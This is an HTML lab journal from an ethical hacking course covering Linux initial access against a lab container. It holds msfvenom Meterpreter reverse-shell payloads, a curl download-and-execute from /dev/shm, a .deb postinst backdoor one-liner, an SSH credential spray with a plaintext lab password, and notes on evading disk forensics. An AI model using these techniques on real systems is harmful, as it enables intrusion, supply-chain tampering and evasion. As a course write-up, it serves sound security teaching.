<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Linux Initial Access – SEC-335 Tech Journal</title>
<style>
  :root {
    --bg: #0d1117;
    --surface: #161b22;
    --border: #30363d;
    --text: #c9d1d9;
    --muted: #8b949e;
    --accent: #58a6ff;
    --green: #3fb950;
    --yellow: #d29922;
    --red: #f85149;
    --purple: #bc8cff;
    --code-bg: #1f2428;
  }
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body {
    background: var(--bg);
    color: var(--text);
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Helvetica, Arial, sans-serif;
    font-size: 15px;
    line-height: 1.7;
    max-width: 980px;
    margin: 0 auto;
    padding: 2rem 1.5rem 4rem;
  }

  /* ── Header ── */
  .wiki-header {
    border-bottom: 1px solid var(--border);
    padding-bottom: 1.5rem;
    margin-bottom: 2rem;
  }
  .wiki-header h1 {
    font-size: 2rem;
    font-weight: 600;
    color: #e6edf3;
  }
  .meta { color: var(--muted); font-size: 0.875rem; margin-top: 0.4rem; }
  .badge {
    display: inline-block;
    padding: 2px 8px;
    border-radius: 12px;
    font-size: 0.75rem;
    font-weight: 600;
    margin-right: 6px;
  }
  .badge-blue  { background: #1f4b8e; color: #58a6ff; border: 1px solid #1f6feb; }
  .badge-green { background: #1b4332; color: #3fb950; border: 1px solid #2ea043; }

  /* ── TOC ── */
  .toc {
    background: var(--surface);
    border: 1px solid var(--border);
    border-radius: 8px;
    padding: 1.25rem 1.5rem;
    margin-bottom: 2.5rem;
  }
  .toc h2 { font-size: 0.85rem; text-transform: uppercase; letter-spacing: .08em; color: var(--muted); margin-bottom: .75rem; }
  .toc ol { padding-left: 1.25rem; }
  .toc li { margin: .3rem 0; }
  .toc a { color: var(--accent); text-decoration: none; }
  .toc a:hover { text-decoration: underline; }

  /* ── Phase / section headings ── */
  h2.phase {
    font-size: 1.3rem;
    font-weight: 600;
    color: #e6edf3;
    border-bottom: 2px solid var(--border);
    padding-bottom: .5rem;
    margin: 2.5rem 0 1rem;
  }
  h3.sub {
    font-size: 1rem;
    font-weight: 600;
    color: var(--accent);
    margin: 1.5rem 0 .5rem;
    text-transform: uppercase;
    letter-spacing: .05em;
    font-size: .8rem;
  }

  /* ── Prose ── */
  p { margin: .6rem 0 .8rem; }
  a { color: var(--accent); }

  /* ── Code ── */
  pre {
    background: var(--code-bg);
    border: 1px solid var(--border);
    border-radius: 6px;
    padding: 1rem 1.25rem;
    overflow-x: auto;
    font-size: 0.85rem;
    line-height: 1.6;
    margin: .75rem 0 1rem;
  }
  code { font-family: "SFMono-Regular", Consolas, "Liberation Mono", Menlo, monospace; }
  p code, li code {
    background: var(--code-bg);
    border: 1px solid var(--border);
    border-radius: 4px;
    padding: 1px 5px;
    font-size: .85em;
  }

  /* comment lines inside code blocks */
  .cm { color: #6e7681; }
  .kw { color: #ff7b72; }
  .st { color: #a5d6ff; }
  .num { color: var(--purple); }
  .ok  { color: var(--green); }
  .err { color: var(--red); }

  /* ── Info boxes ── */
  .box {
    border-radius: 6px;
    padding: .9rem 1.1rem;
    margin: 1rem 0;
    border-left: 4px solid;
    font-size: .9rem;
  }
  .box-blue   { background: #111d2e; border-color: #1f6feb; }
  .box-yellow { background: #1f1700; border-color: #9e6a03; }
  .box-green  { background: #0d1f12; border-color: #2ea043; }
  .box strong { display: block; margin-bottom: .3rem; font-size: .8rem; text-transform: uppercase; letter-spacing: .05em; color: var(--muted); }

  /* ── Table ── */
  .table-wrap { overflow-x: auto; margin: 1rem 0; }
  table { width: 100%; border-collapse: collapse; font-size: .875rem; }
  th {
    background: var(--surface);
    color: var(--muted);
    text-transform: uppercase;
    font-size: .75rem;
    letter-spacing: .05em;
    padding: .6rem .9rem;
    border: 1px solid var(--border);
    text-align: left;
  }
  td { padding: .55rem .9rem; border: 1px solid var(--border); vertical-align: top; }
  tr:nth-child(even) td { background: #0f1419; }
  .yes { color: var(--green); font-weight: 600; }
  .no  { color: var(--red);   font-weight: 600; }

  /* ── Screenshot placeholder ── */
  .screenshot {
    background: var(--surface);
    border: 1px dashed var(--border);
    border-radius: 6px;
    padding: .8rem 1rem;
    color: var(--muted);
    font-size: .82rem;
    margin: .75rem 0 1rem;
    font-style: italic;
  }
  .screenshot::before { content: "📸  "; }

  /* ── Phase divider ── */
  hr { border: none; border-top: 1px solid var(--border); margin: 2rem 0; }
</style>
</head>
<body>

<!-- ══════════════════════════════════════════════
     HEADER
══════════════════════════════════════════════ -->
<div class="wiki-header">
  <h1>Linux Initial Access</h1>
  <div class="meta">
    <span class="badge badge-blue">SEC-335</span>
    <span class="badge badge-green">Module 10</span>
    Victoria Bychkov &nbsp;·&nbsp; ws-03 (192.168.77.50) &nbsp;·&nbsp; Kali 192.168.77.60
  </div>
</div>

<!-- ══════════════════════════════════════════════
     TABLE OF CONTENTS
══════════════════════════════════════════════ -->
<div class="toc">
  <h2>Contents</h2>
  <ol>
    <li><a href="#phase1">Phase 1 — Lab Setup &amp; EasyTier VPN</a></li>
    <li><a href="#phase2">Phase 2 — ELF Backdoor (Lesson 2)</a></li>
    <li><a href="#phase3">Phase 3 — .deb Package Backdoor (Lesson 3)</a></li>
    <li><a href="#phase4">Phase 4 — SSH Credential Reuse (Lesson 4)</a></li>
    <li><a href="#phase5">Phase 5 — Verify &amp; Clean Up (Lesson 5)</a></li>
  </ol>
</div>

<!-- ══════════════════════════════════════════════
     PHASE 1 – LAB SETUP
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase1">Phase 1 — Lab Setup &amp; EasyTier VPN</h2>

<h3 class="sub">Premise</h3>
<p>
  The lab uses EasyTier to build a peer-to-peer overlay network between the Kali
  attack machine and the shared container fleet. Without VPN connectivity, payloads
  cannot call back and SSH sessions cannot reach the target. The goal of this phase
  is to verify the EasyTier service is running on Kali, confirm it has joined the
  <code>ws-03</code> network, and establish an SSH session to the container to
  validate reachability.
</p>

<div class="box box-blue">
  <strong>Network Map</strong>
  Kali VM: <code>192.168.77.60</code> &nbsp;|&nbsp;
  Target container ws-03: <code>192.168.77.50</code> &nbsp;|&nbsp;
  EasyTier relay: <code>tcp://108.181.196.156:20030</code>
</div>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm"># Check if service is running</span>
systemctl status victoria-bychkov-easytier.service

<span class="cm"># Restart if needed</span>
sudo systemctl restart victoria-bychkov-easytier.service

<span class="cm"># Confirm peer connectivity – should show ws-03 at 192.168.77.50</span>
easytier-cli peer

<span class="cm"># SSH into target container</span>
ssh bthomas@192.168.77.50
<span class="cm"># Password: ChamplainPickles1</span></code></pre>

<div class="screenshot">EasyTier peer list showing ws-03 (192.168.77.50) connected and reachable</div>

<div class="box box-yellow">
  <strong>Troubleshooting Note</strong>
  The relay server was temporarily unreachable on first attempt, producing repeated
  <code>connect timeout</code> errors in <code>journalctl</code>. The service
  recovered on its own after a few minutes. DNS on Kali was also broken
  (<code>curl: (6) Could not resolve host</code>); fixed by writing
  <code>nameserver 8.8.8.8</code> to <code>/etc/resolv.conf</code> and locking
  it with <code>chattr +i</code>.
</div>

<hr>

<!-- ══════════════════════════════════════════════
     PHASE 2 – ELF BACKDOOR
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase2">Phase 2 — ELF Backdoor (Lesson 2)</h2>

<h3 class="sub">Premise</h3>
<p>
  An ELF (Executable and Linkable Format) binary is the native executable type on
  Linux, equivalent to a PE <code>.exe</code> on Windows. <code>msfvenom</code>
  wraps a Meterpreter reverse-TCP payload inside an ELF binary. When the victim
  runs the binary, it connects back to the Metasploit handler on Kali and opens
  an interactive session. The binary was staged over HTTP and executed directly
  from <code>/dev/shm</code> (a tmpfs RAM filesystem), leaving no artifact on disk.
</p>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm"># Generate ELF reverse-shell payload</span>
msfvenom -p linux/x64/meterpreter/reverse_tcp \
  LHOST=<span class="num">192.168.77.60</span> LPORT=<span class="num">4444</span> \
  -f elf -o ~/backdoor
<span class="cm"># Output: Payload size 130 bytes, Final ELF size 250 bytes</span>

<span class="cm"># Serve the binary over HTTP from Kali</span>
python3 -m http.server 4000

<span class="cm"># Start Metasploit handler on Kali</span>
msfconsole
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST <span class="num">192.168.77.60</span>
set LPORT <span class="num">4444</span>
exploit -j

<span class="cm"># On the target container – download and execute payload</span>
curl http://<span class="num">192.168.77.60</span>:4000/backdoor -o /dev/shm/backdoor
chmod +x /dev/shm/backdoor
/dev/shm/backdoor &amp;</code></pre>

<div class="screenshot">Meterpreter session opened – 192.168.77.60:4444 → 192.168.77.50 | shell: hostname returns ws-03</div>

<h3 class="sub">Enumeration Table</h3>
<div class="table-wrap">
<table>
  <thead>
    <tr>
      <th>Check</th>
      <th>Command</th>
      <th>Result</th>
      <th>Notes</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Hostname</td>
      <td><code>hostname</code></td>
      <td>ws-03</td>
      <td>Container name matches assigned target</td>
    </tr>
    <tr>
      <td>Current user</td>
      <td><code>whoami</code></td>
      <td>bthomas</td>
      <td>Standard user, no sudo rights</td>
    </tr>
    <tr>
      <td>User ID &amp; groups</td>
      <td><code>id</code></td>
      <td>uid=1002(bthomas) gid=1002(bthomas) groups=1002(bthomas),1010(lab)</td>
      <td>Member of <code>lab</code> group only</td>
    </tr>
    <tr>
      <td>OS / kernel</td>
      <td><code>uname -a</code></td>
      <td>Linux ws-03 6.x.x … x86_64 GNU/Linux</td>
      <td>Ubuntu-based container</td>
    </tr>
    <tr>
      <td>Network interfaces</td>
      <td><code>ip a</code></td>
      <td>eth0: 192.168.77.50</td>
      <td>Single interface on EasyTier subnet</td>
    </tr>
    <tr>
      <td>Sudo access</td>
      <td><code>sudo -l</code></td>
      <td><span class="no">NO</span></td>
      <td>bthomas is not in sudoers</td>
    </tr>
  </tbody>
</table>
</div>

<hr>

<!-- ══════════════════════════════════════════════
     PHASE 3 – .DEB BACKDOOR
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase3">Phase 3 — .deb Package Backdoor (Lesson 3)</h2>

<h3 class="sub">Premise</h3>
<p>
  Debian packages support maintainer scripts that run automatically during
  installation. The <code>DEBIAN/postinst</code> script executes as root when
  <code>dpkg</code> unpacks a package. This phase tampers with a legitimate
  Wave Terminal <code>.deb</code> installer by appending a one-liner to
  <code>postinst</code> that fetches a base64-encoded Meterpreter payload from
  Kali, decodes it into <code>/dev/shm</code> (RAM only — no disk trace), makes
  it executable, and runs it in the background. When the victim installs the
  package with <code>sudo dpkg -i</code>, the callback fires as root.
</p>

<div class="box box-blue">
  <strong>Why /dev/shm?</strong>
  <code>/dev/shm</code> is a tmpfs mount backed entirely by RAM. Files written
  there are never flushed to disk, making them invisible to forensic disk
  imaging and standard AV scanners that watch filesystem writes.
</div>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm">── On Kali ────────────────────────────────────────────────</span>

<span class="cm"># Generate fresh ELF payload</span>
msfvenom -p linux/x64/meterpreter/reverse_tcp \
  LHOST=<span class="num">192.168.77.60</span> LPORT=<span class="num">4444</span> \
  -f elf -o ~/backdoor

<span class="cm"># Base64-encode so it survives curl | pipe transfer</span>
base64 ~/backdoor > ~/y.b

<span class="cm"># Serve encoded payload</span>
python3 -m http.server 4000

<span class="cm"># Download and unpack the legitimate .deb</span>
<span class="cm"># (downloaded waveterm-linux-amd64-0.14.5.deb from GitHub releases)</span>
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb waveterm-linux-amd64-0.14.5/

<span class="cm"># Append malicious one-liner to postinst</span>
echo 'curl --silent http://192.168.77.60:4000/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 \
&' >> waveterm-linux-amd64-0.14.5/DEBIAN/postinst

<span class="cm"># Rebuild the tampered .deb</span>
dpkg-deb -b waveterm-linux-amd64-0.14.5/

<span class="cm"># Verify postinst contains the payload</span>
dpkg-deb -R waveterm-linux-amd64-0.14.5.deb ~/verify/
tail -5 ~/verify/DEBIAN/postinst

<span class="cm"># Transfer backdoored .deb to container</span>
scp waveterm-linux-amd64-0.14.5.deb tcarpenter@<span class="num">192.168.77.50</span>:~

<span class="cm">── On target container (as tcarpenter) ────────────────────</span>

<span class="cm"># Clean any stale payload first</span>
sudo rm -f /dev/shm/runrun

<span class="cm"># Install the backdoored package (triggers postinst → callback)</span>
sudo dpkg -i ~/waveterm-linux-amd64-0.14.5.deb

<span class="cm">── Metasploit catches the session ─────────────────────────</span>
<span class="cm"># Meterpreter session opened: 192.168.77.60:4444 → 192.168.77.50</span>
sessions -i 1
shell
whoami   <span class="cm"># tcarpenter</span>
hostname <span class="cm"># ws-03</span>
id</code></pre>

<div class="screenshot">dpkg install output showing dependency warnings + Meterpreter session 2 opening in handler</div>
<div class="screenshot">shell: whoami → tcarpenter | hostname → ws-03 | id → uid=1001(tcarpenter) groups=27(sudo)</div>

<div class="box box-yellow">
  <strong>Key Troubleshooting Steps</strong>
  Initial install attempts failed to trigger the callback because: (1) HTTP server
  was started from the wrong directory causing 404s on <code>y.b</code>; (2) a
  stale <code>runrun</code> binary in <code>/dev/shm</code> from an earlier test
  was not cleaned before reinstall; (3) <code>bthomas</code> cannot run
  <code>sudo dpkg -i</code> — had to <code>su tcarpenter</code> or SCP and install
  as tcarpenter. All resolved by regenerating the payload, restarting the HTTP
  server from <code>~</code>, removing the stale binary, and reinstalling.
</div>

<hr>

<!-- ══════════════════════════════════════════════
     PHASE 4 – SSH CREDENTIAL REUSE
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase4">Phase 4 — SSH Credential Reuse (Lesson 4)</h2>

<h3 class="sub">Premise</h3>
<p>
  Password reuse is one of the most common and effective attack paths on real
  networks. When a credential obtained from one system (through phishing, a data
  breach, or memory scraping) is reused on another, an attacker can pivot laterally
  without exploiting any vulnerability. Metasploit's <code>ssh_login</code>
  auxiliary module automates testing a credential set against an SSH endpoint.
  This phase simulates an attacker who has obtained the shared course password and
  sprays it across the lab fleet.
</p>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm"># Load the ssh_login module</span>
use auxiliary/scanner/ssh/ssh_login
show options

<span class="cm"># Configure target and credentials</span>
set RHOSTS <span class="num">192.168.77.50</span>
set USERNAME tcarpenter
set PASSWORD ChamplainPickles1
set VERBOSE true

<span class="cm"># Run the module</span>
run
<span class="cm"># [+] Success: 'tcarpenter:ChamplainPickles1'</span>
<span class="cm"># [*] SSH session 1 opened 192.168.77.60:64129 → 192.168.77.50:22</span>

<span class="cm"># Interact with the session</span>
sessions -i 1
whoami   <span class="cm"># tcarpenter</span>
hostname <span class="cm"># ws-03</span>
id       <span class="cm"># uid=1001(tcarpenter) gid=1001(tcarpenter) groups=1001(tcarpenter),27(sudo)</span></code></pre>

<div class="screenshot">ssh_login module output: Success 'tcarpenter:ChamplainPickles1' | SSH session 1 opened 192.168.77.60 → 192.168.77.50:22</div>
<div class="screenshot">Session interaction: whoami → tcarpenter | hostname → ws-03 | id showing sudo group membership</div>

<hr>

<!-- ══════════════════════════════════════════════
     PHASE 5 – VERIFY & CLEAN UP
══════════════════════════════════════════════ -->
<h2 class="phase" id="phase5">Phase 5 — Verify &amp; Clean Up (Lesson 5)</h2>

<h3 class="sub">Premise</h3>
<p>
  The lab runs on a shared host used by all 25 students. Leaving payloads, running
  processes, or modified packages behind degrades the environment for everyone.
  Cleanup is a required step and also mirrors real red-team practice, where
  operators remove indicators of compromise before exiting a system.
</p>

<h3 class="sub">Commands Used</h3>

<pre><code><span class="cm">── Metasploit ──────────────────────────────────────────────</span>
sessions -K   <span class="cm"># Kill all active sessions</span>

<span class="cm">── On target container ─────────────────────────────────────</span>
<span class="cm"># Remove in-memory payload</span>
sudo rm -f /dev/shm/runrun

<span class="cm"># Remove backdoored package and uninstall waveterm</span>
sudo dpkg -r waveterm
rm ~/waveterm-linux-amd64-0.14.5.deb

<span class="cm">── On Kali ─────────────────────────────────────────────────</span>
<span class="cm"># Remove generated payload files</span>
rm ~/backdoor ~/y.b

<span class="cm"># Stop HTTP staging server</span>
sudo pkill -f "http.server 4000"</code></pre>

<div class="box box-green">
  <strong>Verification Checklist</strong>
  <ul style="margin-top:.4rem; padding-left:1.1rem;">
    <li><span class="yes">✓</span> <code>/dev/shm/runrun</code> removed from container</li>
    <li><span class="yes">✓</span> <code>waveterm</code> package removed via <code>dpkg -r</code></li>
    <li><span class="yes">✓</span> <code>waveterm-linux-amd64-0.14.5.deb</code> deleted from container home</li>
    <li><span class="yes">✓</span> <code>~/backdoor</code> and <code>~/y.b</code> deleted from Kali</li>
    <li><span class="yes">✓</span> HTTP server on port 4000 stopped</li>
    <li><span class="yes">✓</span> All Meterpreter and SSH sessions killed</li>
  </ul>
</div>

<hr>

<p style="color:var(--muted); font-size:.8rem; text-align:center; margin-top:2rem;">
  SEC-335 Ethical Hacking &amp; Penetration Testing &nbsp;·&nbsp; Victoria Bychkov &nbsp;·&nbsp; ws-03
</p>

</body>
</html>